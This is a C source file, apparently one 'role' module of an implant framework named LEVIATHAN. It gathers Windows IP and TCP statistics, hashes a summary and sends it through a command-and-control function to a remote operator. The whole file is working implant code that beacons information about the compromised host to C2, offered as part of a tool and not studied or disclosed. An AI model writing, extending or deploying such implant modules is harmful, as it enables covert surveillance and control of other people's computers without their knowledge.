/*
 * LEVIATHAN — SENTINEL (Tier 2, Defense)
 * Network surveillance digest. Snapshots IP + TCP counter tables via
 * GetIpStatistics / GetTcpStatistics, hashes the summary, and emits
 * the hash to C2 so the operator has a moving picture of host traffic
 * without ever capturing payloads.
 *
 * Strictly Windows counters — no raw sockets, no PCAP.
 */

#include "../include/roles.h"
#include <iphlpapi.h>

#pragma comment(lib, "iphlpapi.lib")

void lv_role_sentinel(void) {
    MIB_IPSTATS ip_stats;
    MIB_TCPSTATS tcp_stats;
    if (GetIpStatistics(&ip_stats)  != NO_ERROR) return;
    if (GetTcpStatistics(&tcp_stats) != NO_ERROR) return;

    u8 summary[64];
    u32 p = 0;
    *(u32 *)(summary + p) = ip_stats.dwInReceives;       p += 4;
    *(u32 *)(summary + p) = ip_stats.dwInDelivers;        p += 4;
    *(u32 *)(summary + p) = ip_stats.dwOutRequests;      p += 4;
    *(u32 *)(summary + p) = tcp_stats.dwActiveOpens;     p += 4;
    *(u32 *)(summary + p) = tcp_stats.dwPassiveOpens;    p += 4;
    *(u32 *)(summary + p) = tcp_stats.dwAttemptFails;    p += 4;
    *(u32 *)(summary + p) = tcp_stats.dwEstabResets;     p += 4;
    *(u64 *)(summary + p) = GetTickCount64();            p += 8;

    u8 hash[SHA3_512_BYTES];
    sha3_512(summary, p, hash);
    lv_c2_send(hash, sizeof(hash));
}
